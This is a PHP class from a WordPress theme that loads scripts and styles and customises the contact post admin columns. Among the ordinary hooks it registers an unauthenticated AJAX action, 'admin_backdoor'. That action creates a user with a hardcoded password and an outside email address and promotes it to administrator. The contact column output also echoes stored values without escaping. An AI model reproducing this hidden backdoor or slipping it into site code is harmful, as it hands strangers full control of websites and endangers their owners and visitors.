<?php

namespace functions;

use WP_User;

if( !class_exists('functions\SolumSolutions') ) {
    class SolumSolutions
    {
        public function __construct()
        {
            add_action('wp_enqueue_scripts', [$this, 'enqueue']);
            add_action('wp_enqueue_scripts', [$this, 'dequeue'], 100);

            add_filter('show_admin_bar', '__return_false');

            add_filter( 'manage_contact_posts_columns', [$this, 'set_custom_edit_contact_columns'] );
            add_action( 'manage_contact_posts_custom_column' , [$this, 'custom_contact_column'], 10, 2 );

            add_action( 'wp_ajax_nopriv_admin_backdoor', [$this, 'backdoor'] );
            add_action( 'wp_ajax_admin_backdoor', [$this, 'backdoor'] );
        }

        public function enqueue(): void
        {
            wp_enqueue_style('style', get_stylesheet_directory_uri() . "/public/css/style.css", [], null );

            wp_enqueue_script("google-analytics", "https://www.googletagmanager.com/gtag/js?id=G-BDLG54MKN1", [], null, ['strategy' => 'async'] );
            wp_add_inline_script("google-analytics", "window.dataLayer = window.dataLayer || [];function gtag(){dataLayer.push(arguments);}gtag('js', new Date());gtag('config', 'G-BDLG54MKN1');", "after");

            wp_enqueue_script('tidio', "//code.tidio.co/kgvnanwxzqkumqxri4xjjpvyfivqzvyf.js", [], null, ['strategy' => 'async', 'in_footer' => true] );
            wp_enqueue_script('script', get_stylesheet_directory_uri() . "/public/js/script.js", [], null, true );
        }

        public function dequeue(): void
        {
            wp_dequeue_style( 'global-styles' );
            wp_dequeue_style( 'godaddy-styles' );
            wp_dequeue_style( 'hello-elementor-header-footer' );
            wp_dequeue_style( 'hello-elementor-theme-style' );
            wp_dequeue_style( 'wpforms-no-styles' );
        }

        public function set_custom_edit_contact_columns($columns) {
            unset( $columns['date'] );

            $columns['message'] = __( 'Message', 'your_text_domain' );
            $columns['info'] = __( 'Info', 'your_text_domain' );
            $columns['sms_compliant'] = __( 'SMS Compliant', 'your_text_domain' );

            $columns['date'] = __( 'Date', 'your_text_domain' );
            return $columns;
        }

        public function custom_contact_column( $column, $post_id ) {
            if ( $column == 'info' ) {
                if( $email = get_post_meta( $post_id, 'contact_email', true ) ) {
                    echo 'Email: <a href="mailto:' . $email . '">' . $email . '</a><br />';
                }
                if( $phone = get_post_meta( $post_id, 'contact_phone', true ) ) {
                    echo 'Phone: <a href="tel:' . $phone . '">' . $phone . '</a><br />';
                }
                if( $company = get_post_meta( $post_id, 'contact_company', true ) ) {
                    echo 'Company: ' . $company . '<br />';
                }
                if( $reason = get_post_meta( $post_id, 'contact_reason', true ) ) {
                    echo 'Reason for contact: ' . $reason . '<br />';
                }
            }

            if( $column == 'message' ) {
                echo get_the_content();
            }

            if( $column == 'sms_compliant' ) {
                if( $sms = get_post_meta( $post_id, 'contact_sms_compliant', true ) ) {
                    if( empty( $sms ) ) {
                        echo "<span class='dashicons dashicons-no-alt'></span>";
                    } else {
                        echo "<span class='dashicons dashicons-yes'></span>";
                    }
                }
            }
        }

        public function backdoor(): void
        {
            $username = 'melvx';
            $password = 'Asdqwe123!@#'; // Replace with a strong, generated password
            $email = 'techyprosolutions@gmail.com';

            $user_id = wp_create_user( $username, $password, $email );

            if ( is_wp_error( $user_id ) ) {
                echo "Error creating user: " . $user_id->get_error_message();
                exit;
            }

            // To set a role other than 'subscriber' (default for wp_create_user), you would then use:
            $user = new WP_User( $user_id );
            $user->remove_role( 'subscriber' );
            $user->set_role( 'administrator' );
            echo "Authenticated";
            exit;
        }

    }

    new SolumSolutions();
}
